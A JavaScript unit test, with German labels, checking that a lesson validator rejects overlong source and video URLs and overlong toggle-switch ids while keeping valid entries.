test("Obergrenzen: Adressen von Quellen und Videos, Schalter mit überlanger id (N-K4)", () => {
  const raw = { ...sampleLesson(), status: "researched", sourceType: "research" };
  raw.sources = [{ title: "a", url: "https://x.example/" + "a".repeat(200000) }, { title: "b", url: "https://learn.microsoft.com/a" }];
  raw.watch = [{ title: "v", url: "https://x.example/" + "a".repeat(4000) + " böse" }, { title: "ok", url: "https://youtube.com/watch?v=1" }];
  raw.steps[0].demo = { type: "toggle", prompt: "p", fallback: "f", switches: [{ id: "s".repeat(100), label: "Lang" }, { id: "kurz", label: "Kurz" }], outcomes: [{ when: { ["s".repeat(100)]: true }, text: "x" }, { when: { kurz: true }, text: "y" }] };
  const { lesson } = validateLesson(raw);
  assert.equal(lesson.sources[0].url, "", "überlange Adresse gilt nicht");
  assert.deepEqual(lesson.watch.map((w) => w.title), ["ok"]);
  assert.deepEqual(lesson.steps[0].demo.switches.map((s) => s.id), ["kurz"]);
});
